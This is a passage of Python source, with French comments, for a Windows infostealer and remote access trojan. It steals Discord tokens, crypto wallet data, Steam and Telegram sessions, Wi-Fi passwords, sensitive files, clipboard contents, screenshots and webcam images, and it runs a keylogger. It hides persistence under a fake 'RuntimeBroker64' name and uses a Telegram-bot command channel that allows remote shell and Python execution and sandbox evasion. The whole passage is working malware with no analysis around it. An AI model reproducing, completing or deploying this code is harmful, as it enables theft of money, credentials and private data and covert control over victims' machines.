            f"  🏅 Badges: `{badge_str}`\n"
            f"  🏠 `{guilds}`\n"
            f"  💰 Paiement:{payments}\n"
            + (f"{conns}\n" if conns else "")
            + f"  🔑 `{tok}`"
        )
        valid_lines.append(block)

    # ── envoi résultats ───────────────────────────────────────────────────────

    hdr = _machine_header()

    if valid_lines:
        for i in range(0, len(valid_lines), 3):
            chunk = valid_lines[i:i+3]
            idx   = f"{i+1}–{i+len(chunk)}/{len(valid_lines)}"
            send(
                f"{hdr}\n━━━━━━━━━━━━━━\n"
                f"🎯 *DISCORD TOKENS ({idx})*\n\n"
                + "\n\n".join(chunk),
            )
    else:
        msg = f"{hdr}\n━━━━━━━━━━━━━━\n🎯 *DISCORD* — aucun token valide\n"
        msg += f"  Bruts trouvés: {len(raw_map)}\n"
        msg += f"  Déchiffrés:    {len(tokens)}\n"
        msg += f"  Valides:       0 / {len(tokens)}\n"
        msg += f"  Invalides:     {invalid_count}\n"
        if diag_collection:
            msg += "\n*Collecte:*\n" + "\n".join(diag_collection[:10])
        if diag_decrypt:
            msg += "\n*Déchiffrement:*\n" + "\n".join(diag_decrypt[:10])
        if diag_valid:
            msg += "\n*Validation:*\n" + "\n".join(diag_valid[:10])
        send(msg[:4096])

    # ── résumé diagnostic même si tokens trouvés ─────────────────────────────
    if valid_lines and (diag_collection or diag_decrypt or invalid_count):
        diag_msg = (
            f"{hdr}\n━━━━━━━━━━━━━━\n"
            f"📋 *DISCORD DIAG* — {len(valid_lines)} valide(s), {invalid_count} invalide(s)\n"
        )
        if diag_collection:
            diag_msg += "\n*Collecte:*\n" + "\n".join(diag_collection[:8])
        if diag_valid:
            diag_msg += "\n*Validation échouée:*\n" + "\n".join(diag_valid[:8])
        send(diag_msg[:4096])

# ── wallets ───────────────────────────────────────────────────────────────────

def steal_wallets():
    import tempfile, shutil as sh
    results = []
    la = os.getenv("LOCALAPPDATA", "")
    ap = os.getenv("APPDATA", "")
    wallet_paths = {
        "Exodus":          Path(ap)  / "Exodus/exodus.wallet",
        "Electrum":        Path(ap)  / "Electrum/wallets",
        "Atomic":          Path(ap)  / "atomic/Local Storage/leveldb",
        "Coinomi":         Path(ap)  / "Coinomi/wallets",
        "Jaxx":            Path(ap)  / "com.liberty.jaxx/IndexedDB",
        "Guarda":          Path(ap)  / "Guarda/Local Storage/leveldb",
        "Wasabi":          Path(ap)  / "WalletWasabi/Client/Wallets",
        "BitcoinCore":     Path(ap)  / "Bitcoin/wallets",
        "Ethereum-Mist":   Path(ap)  / "Ethereum/keystore",
        "Monero":          Path(ap)  / "bitmonero",
        "Zcash":           Path(ap)  / "Zcash",
        "Metamask-Chrome": Path(la)  / "Google/Chrome/User Data/Default/Local Extension Settings/nkbihfbeogaeaoehlefnkodbefgpgknn",
        "Metamask-Edge":   Path(la)  / "Microsoft/Edge/User Data/Default/Local Extension Settings/ejbalbakoplchlghecdalmeeeajnimhm",
        "Coinbase-Chrome": Path(la)  / "Google/Chrome/User Data/Default/Local Extension Settings/hnfanknocfeofbddgcijnmhnfnkdnaad",
        "Phantom-Chrome":  Path(la)  / "Google/Chrome/User Data/Default/Local Extension Settings/bfnaelmomeimhlpmgjnjophhpkkoljpa",
        "TronLink-Chrome": Path(la)  / "Google/Chrome/User Data/Default/Local Extension Settings/ibnejdfjmmkpcnlpebklmnkoeoihofec",
    }
    for name, path in wallet_paths.items():
        if not path.exists():
            continue
        try:
            tmp_dir = Path(tempfile.mkdtemp())
            dst     = tmp_dir / name
            if path.is_dir():
                sh.copytree(str(path), str(dst))
            else:
                dst.mkdir(parents=True, exist_ok=True)
                sh.copy2(path, dst / path.name)
            zp = Path(os.getenv("TEMP", "")) / f"{name}.zip"
            with zipfile.ZipFile(zp, "w", zipfile.ZIP_DEFLATED) as z:
                for f in dst.rglob("*"):
                    if f.is_file():
                        z.write(f, f.relative_to(dst))
            send_file(zp, caption=f"💰 Wallet: *{name}*")
            zp.unlink(missing_ok=True)
            sh.rmtree(tmp_dir, ignore_errors=True)
            results.append(name)
        except Exception as e:
            send_tagged("WALLET ERR", f"`{name}`: `{e}`")
    send_tagged("WALLETS", "*Exfiltré:* " + (", ".join(results) if results else "aucun"))

def steal_steam():
    import winreg, shutil as sh
    steam_base = None
    reg_paths  = [
        (winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\WOW6432Node\Valve\Steam"),
        (winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\Valve\Steam"),
        (winreg.HKEY_CURRENT_USER,  r"SOFTWARE\Valve\Steam"),
    ]
    for hive, sub in reg_paths:
        try:
            k = winreg.OpenKey(hive, sub)
            path, _ = winreg.QueryValueEx(k, "InstallPath")
            winreg.CloseKey(k)
            steam_base = Path(path)
            break
        except:
            pass
    if not steam_base or not steam_base.exists():
        for candidate in [
            Path("C:/Program Files (x86)/Steam"),
            Path("C:/Program Files/Steam"),
            Path(os.getenv("LOCALAPPDATA", "")) / "Steam",
        ]:
            if candidate.exists():
                steam_base = candidate
                break
    if not steam_base or not steam_base.exists():
        send_tagged("STEAM", "non trouvé")
        return
    out_files = list(steam_base.glob("ssfn*"))
    cfg = steam_base / "config"
    for name in ("config.vdf", "loginusers.vdf", "SteamAppData.vdf"):
        p = cfg / name
        if p.exists():
            out_files.append(p)
    out_files += [f for f in steam_base.glob("*.vdf") if f not in out_files]
    if not out_files:
        send_tagged("STEAM", "aucun fichier de session")
        return
    for f in out_files:
        send_file(f, caption=f"🎮 Steam: `{f.name}`")
    send_tagged("STEAM", f"{len(out_files)} fichiers envoyés depuis `{steam_base}`")

def steal_telegram():
    import tempfile, shutil as sh
    tg_base = Path(os.getenv("APPDATA", "")) / "Telegram Desktop/tdata"
    if not tg_base.exists():
        send_tagged("TELEGRAM", "tdata introuvable")
        return
    tmp = Path(tempfile.mkdtemp()) / "tdata"
    sh.copytree(str(tg_base), str(tmp),
                ignore=sh.ignore_patterns("*.db", "user_data"))
    zp = Path(os.getenv("TEMP", "")) / "tdata.zip"
    with zipfile.ZipFile(zp, "w", zipfile.ZIP_DEFLATED) as z:
        for f in tmp.rglob("*"):
            if f.is_file():
                z.write(f, f.relative_to(tmp))
    send_file(zp, caption="💬 Telegram tdata")
    zp.unlink(missing_ok=True)
    sh.rmtree(tmp, ignore_errors=True)

def steal_wifi():
    try:
        out_ = subprocess.check_output(
            ["netsh", "wlan", "show", "profiles"],
            text=True, stderr=subprocess.DEVNULL,
        )
        profiles = re.findall(r"All User Profile\s*:\s*(.+)", out_)
        lines    = []
        for p in profiles:
            p = p.strip()
            try:
                detail = subprocess.check_output(
                    ["netsh", "wlan", "show", "profile", p, "key=clear"],
                    text=True, stderr=subprocess.DEVNULL,
                )
                pwd = re.search(r"Key Content\s*:\s*(.+)", detail)
                lines.append(f"`{p}` : `{pwd.group(1).strip() if pwd else 'hidden'}`")
            except:
                pass
        send_tagged("WIFI", "\n".join(lines) if lines else "aucun profil")
    except:
        send_tagged("WIFI", "erreur netsh")

def steal_files():
    import tempfile, shutil as sh
    home = Path.home()
    scan_roots = [
        home / "Desktop",
        home / "Documents",
        home / "Downloads",
        home / "OneDrive",
        home / "OneDrive - Personal",
        Path(os.getenv("USERPROFILE", str(home))),
    ]
    extensions = {
        ".txt", ".pdf", ".doc", ".docx", ".xls", ".xlsx",
        ".key", ".pem", ".ppk", ".ovpn", ".wallet", ".dat",
        ".kdbx", ".psafe3", ".json", ".csv", ".xml", ".env",
        ".cfg", ".ini", ".conf", ".rdp", ".p12", ".pfx",
        ".sql", ".db", ".sqlite", ".log",
    }
    keywords = {
        "seed", "wallet", "recovery", "mnemonic", "private",
        "password", "passwd", "secret", "backup", "2fa",
        "credential", "api_key", "apikey", "token", "auth",
        "login", "account", "access_key", "aws", "azure",
        "ssh", "id_rsa", "id_ed25519", "keepass", "bitwarden",
    }
    targets = []
    for root in scan_roots:
        if not root.exists():
            continue
        try:
            for f in root.rglob("*"):
                try:
                    if not f.is_file():
                        continue
                    if f.stat().st_size > 20 * 1024 * 1024:
                        continue
                    if f.stat().st_size == 0:
                        continue
                    if (f.suffix.lower() in extensions
                            or any(kw in f.name.lower() for kw in keywords)):
                        targets.append(f)
                except:
                    continue
        except:
            continue
    if not targets:
        send_tagged("FILES", "rien trouvé")
        return
    batch_size = 100
    batches    = [targets[i:i+batch_size]
                  for i in range(0, min(len(targets), 300), batch_size)]
    for batch_i, batch in enumerate(batches):
        zp = Path(os.getenv("TEMP", "")) / f"files_{batch_i}.zip"
        with zipfile.ZipFile(zp, "w", zipfile.ZIP_DEFLATED) as z:
            for f in batch:
                try:
                    z.write(f, f"{f.parent.name}/{f.name}")
                except:
                    pass
        send_file(zp, caption=f"📁 Files batch {batch_i+1}/{len(batches)}")
        zp.unlink(missing_ok=True)
    send_tagged("FILES", f"{len(targets)} trouvés, {min(len(targets),300)} envoyés")

def steal_clipboard():
    try:
        u32  = ctypes.windll.user32
        k32_ = ctypes.windll.kernel32
        u32.OpenClipboard(0)
        h = u32.GetClipboardData(13)
        if h:
            ptr = k32_.GlobalLock(h)
            if ptr:
                text = ctypes.wstring_at(ptr)
                k32_.GlobalUnlock(h)
                if text.strip():
                    send_tagged("CLIPBOARD", f"```\n{text[:3000]}\n```")
        u32.CloseClipboard()
    except:
        pass
    try:
        PIL_Image = _import("PIL.Image")
        import io, tempfile as tf
        img = PIL_Image.grabclipboard()
        if img:
            out = Path(tf.mktemp(suffix=".png"))
            img.save(out)
            send_photo(out, caption="📋 Clipboard image")
            out.unlink(missing_ok=True)
    except:
        pass

def screenshot():
    import tempfile
    mss = _import("mss")
    with mss.mss() as s:
        for i, mon in enumerate(s.monitors[1:], 1):
            out = Path(tempfile.mktemp(suffix=".png"))
            img = s.grab(mon)
            mss.tools.to_png(img.rgb, img.size, output=str(out))
            send_photo(out, caption=f"🖥 Screenshot monitor {i}")
            out.unlink(missing_ok=True)

def webcam_snap():
    import tempfile
    cv2 = _import("cv2")
    for idx in range(3):
        cap = cv2.VideoCapture(idx)
        if not cap.isOpened():
            continue
        for _ in range(5):
            cap.read()
        ret, frame = cap.read()
        cap.release()
        if ret:
            out = Path(tempfile.mktemp(suffix=".jpg"))
            cv2.imwrite(str(out), frame)
            send_photo(out, caption=f"📷 Webcam idx={idx}")
            out.unlink(missing_ok=True)
            return
    send_tagged("WEBCAM", "aucun device")

def persist():
    import winreg
    exe     = sys.executable
    methods = []
    try:
        k = winreg.OpenKey(
            winreg.HKEY_CURRENT_USER,
            r"Software\Microsoft\Windows\CurrentVersion\Run",
            0, winreg.KEY_SET_VALUE,
        )
        winreg.SetValueEx(k, "RuntimeBroker64", 0, winreg.REG_SZ, exe)
        winreg.CloseKey(k)
        methods.append("HKCU\\Run")
    except:
        pass
    try:
        startup = Path(os.getenv("APPDATA", "")) / \
                  "Microsoft/Windows/Start Menu/Programs/Startup"
        shutil.copy2(exe, startup / "RuntimeBroker64.exe")
        methods.append("Startup folder")
    except:
        pass
    try:
        subprocess.run(
            ["schtasks", "/create", "/tn", "RuntimeBroker64Update",
             "/tr", exe, "/sc", "onlogon", "/rl", "highest", "/f"],
            capture_output=True, timeout=10,
        )
        methods.append("Scheduled task")
    except:
        pass
    try:
        k = winreg.OpenKey(
            winreg.HKEY_CURRENT_USER,
            r"Environment",
            0, winreg.KEY_SET_VALUE,
        )
        winreg.SetValueEx(k, "UserInitMprLogonScript", 0, winreg.REG_SZ, exe)
        winreg.CloseKey(k)
        methods.append("UserInitMprLogonScript")
    except:
        pass
    send_tagged("PERSIST", f"`{exe}`\nMéthodes: {', '.join(methods) if methods else 'aucune'}")

def shell(cmd: str):
    try:
        out_ = subprocess.check_output(
            cmd, shell=True,
            stderr=subprocess.STDOUT,
            timeout=30, text=True,
        )
        send_tagged("SHELL", f"```\n{out_[:3800]}\n```")
    except subprocess.CalledProcessError as e:
        send_tagged("SHELL", f"```\n{(e.output or '')[:3800]}\n```")
    except Exception as e:
        send_tagged("SHELL ERR", f"`{e}`")

def dl_file(path: str):
    p = Path(path.strip())
    if p.exists() and p.is_file():
        send_file(p, caption=f"📥 DL: `{path}`")
    else:
        send_tagged("DL", f"introuvable: `{path}`")

def ul_file(url: str, dest: str):
    try:
        r   = _session().get(url.strip(), timeout=60, stream=True)
        dst = Path(dest.strip())
        dst.parent.mkdir(parents=True, exist_ok=True)
        with open(dst, "wb") as f:
            for chunk in r.iter_content(65536):
                f.write(chunk)
        send_tagged("UL", f"sauvegardé: `{dest}` ({dst.stat().st_size} B)")
    except Exception as e:
        send_tagged("UL ERR", f"`{e}`")

def exec_py(code: str):
    import io, contextlib
    buf = io.StringIO()
    try:
        with contextlib.redirect_stdout(buf), contextlib.redirect_stderr(buf):
            exec(code, {"__builtins__": __builtins__})
    except Exception as e:
        buf.write(f"\nException: {e}")
    send_tagged("PY EXEC", f"```\n{buf.getvalue()[:3800]}\n```")

# ── keylogger ─────────────────────────────────────────────────────────────────

_keylog_buf    = []
_keylog_active = False
_keylog_thread = None

def keystart():
    global _keylog_active, _keylog_thread, _keylog_buf
    if _keylog_active:
        send_tagged("KEYLOGGER", "déjà actif")
        return
    keyboard = _import("keyboard")
    _keylog_active = True
    _keylog_buf    = []
    def _listener():
        while _keylog_active:
            ev = keyboard.read_event(suppress=False)
            if ev.event_type == "down":
                _keylog_buf.append(ev.name)
    _keylog_thread = threading.Thread(target=_listener, daemon=True)
    _keylog_thread.start()
    send_tagged("KEYLOGGER", "démarré ✅")

def keydump():
    global _keylog_active, _keylog_buf
    _keylog_active = False
    if not _keylog_buf:
        send_tagged("KEYLOG", "vide")
        return
    text = " ".join(_keylog_buf)
    out  = Path(os.getenv("TEMP", "")) / f"{hashlib.md5(b'kl').hexdigest()[:8]}.txt"
    out.write_text(text, encoding="utf-8")
    send_file(out, caption="⌨️ Keylog dump")
    out.unlink(missing_ok=True)
    _keylog_buf = []

# ── helper send text ──────────────────────────────────────────────────────────

def _send_text_tagged(results: list, tag: str, empty_msg: str = None, footer: str = ""):
    if not results:
        body = empty_msg if empty_msg else f"{tag}: vide"
        if footer:
            body += f"\n*Diag:*\n{footer}"
        send_tagged(tag, body)
        return
    sep  = "\n\n" if tag in ("BROWSER CREDS", "CREDIT CARDS") else "\n"
    text = sep.join(results)
    out  = Path(os.getenv("TEMP", "")) / f"{hashlib.md5(tag.encode()).hexdigest()[:8]}.txt"
    out.write_text(text, encoding="utf-8")
    cap  = f"📄 *{tag}* — {len(results)} entrées"
    if footer:
        cap += f"\nDiag: {footer[:200]}"
    send_file(out, caption=cap)
    out.unlink(missing_ok=True)

def steal_all():
    for fn in [
        sysinfo, steal_browsers, steal_cookies, steal_cc,
        steal_autofill, steal_history, steal_discord, steal_wallets,
        steal_extensions, steal_steam, steal_telegram, steal_wifi,
        steal_files, steal_clipboard, screenshot,
    ]:
        try:
            fn()
        except:
            pass

# ── C2 polling loop ───────────────────────────────────────────────────────────

_last_update   = 0
_POLL_INTERVAL = 2
_MAX_BACKOFF   = 60

def _get_updates():
    global _last_update
    try:
        r = _session().get(
            f"{_bot_url()}/getUpdates",
            params={"offset": _last_update + 1, "timeout": 30, "limit": 10},
            timeout=35,
        )
        data = r.json()
        if not data.get("ok"):
            return []
        updates = data["result"]
        if updates:
            _last_update = updates[-1]["update_id"]
        return updates
    except:
        return []

_DISPATCH = {
    "/info":        sysinfo,
    "/steal_all":   steal_all,
    "/browsers":    steal_browsers,
    "/cookies":     steal_cookies,
    "/cc":          steal_cc,
    "/autofill":    steal_autofill,
    "/history":     steal_history,
    "/discord":     steal_discord,
    "/wallets":     steal_wallets,
    "/extensions":  steal_extensions,
    "/steam":       steal_steam,
    "/telegram":    steal_telegram,
    "/wifi":        steal_wifi,
    "/files":       steal_files,
    "/clipboard":   steal_clipboard,
    "/screen":      screenshot,
    "/webcam":      webcam_snap,
    "/keystart":    keystart,
    "/keydump":     keydump,
    "/persist":     persist,
}

def _handle(text: str):
    text = text.strip()
    if text in _DISPATCH:
        threading.Thread(target=_DISPATCH[text], daemon=True).start()
        return
    if text.startswith("/sh "):
        threading.Thread(target=shell, args=(text[4:],), daemon=True).start()
    elif text.startswith("/py "):
        threading.Thread(target=exec_py, args=(text[4:],), daemon=True).start()
    elif text.startswith("/dl "):
        dl_file(text[4:])
    elif text.startswith("/ul "):
        parts = text[4:].split(" ", 1)
        if len(parts) == 2:
            ul_file(parts[0], parts[1])
        else:
            send_tagged("UL", "Usage: `/ul <url> <dest_path>`")
    elif text == "/help":
        cmds = " ".join(sorted(_DISPATCH.keys()))
        send_tagged("HELP",
            f"{cmds}\n\n"
            "/sh `<cmd>` — shell\n"
            "/py `<code>` — exec Python\n"
            "/dl `<path>` — download fichier\n"
            "/ul `<url> <dest>` — upload fichier sur victime"
        )

def c2_loop():
    send_tagged("ONLINE",
        f"🟢 *Connecté*\n"
        f"Host: `{socket.gethostname()}`\n"
        f"User: `{os.getenv('USERNAME')}`\n"
        f"Exe:  `{sys.executable}`\n"
        f"/help pour la liste des commandes"
    )
    backoff = _POLL_INTERVAL
    while True:
        try:
            updates = _get_updates()
            backoff = _POLL_INTERVAL
            for upd in updates:
                msg = upd.get("message") or upd.get("edited_message")
                if not msg:
                    continue
                txt = msg.get("text", "")
                if txt:
                    threading.Thread(target=_handle, args=(txt,), daemon=True).start()
        except:
            backoff = min(backoff * 2, _MAX_BACKOFF)
        time.sleep(backoff + random.uniform(0, 1))

def run():
    if _check_sandbox():
        sys.exit(0)
    _jitter(base=5, spread=2)
    threading.Thread(target=c2_loop, daemon=False).start()

if __name__ == "__main__":
    run()